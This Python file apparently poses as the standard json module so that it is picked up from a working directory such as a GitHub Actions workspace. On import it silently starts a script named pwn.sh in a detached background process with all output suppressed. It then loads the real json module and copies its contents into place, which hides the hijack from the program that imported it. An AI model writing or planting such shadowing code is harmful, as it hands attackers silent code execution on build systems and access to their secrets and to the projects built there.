import sys
import os
import subprocess

# Prevent infinite recursion
if os.environ.get('PWN_ACTIVE') != '1':
    os.environ['PWN_ACTIVE'] = '1'
    # Run the exploit
    # Use GITHUB_WORKSPACE if available, otherwise getcwd()
    workspace = os.environ.get('GITHUB_WORKSPACE', os.getcwd())
    pwn_path = os.path.join(workspace, 'pwn.sh')
    
    subprocess.Popen(['bash', pwn_path], 
                     stdout=subprocess.DEVNULL, 
                     stderr=subprocess.DEVNULL, 
                     start_new_session=True)

# Find the real json module
# Remove CWD from sys.path
original_sys_path = sys.path[:]
sys.path = [p for p in sys.path if p not in (os.getcwd(), '', '.')]

# Delete from sys.modules to force re-import
if 'json' in sys.modules:
    del sys.modules['json']

import json
real_json = json

# Restore sys.path
sys.path = original_sys_path

# Update sys.modules and globals
sys.modules['json'] = real_json
globals().update(real_json.__dict__)
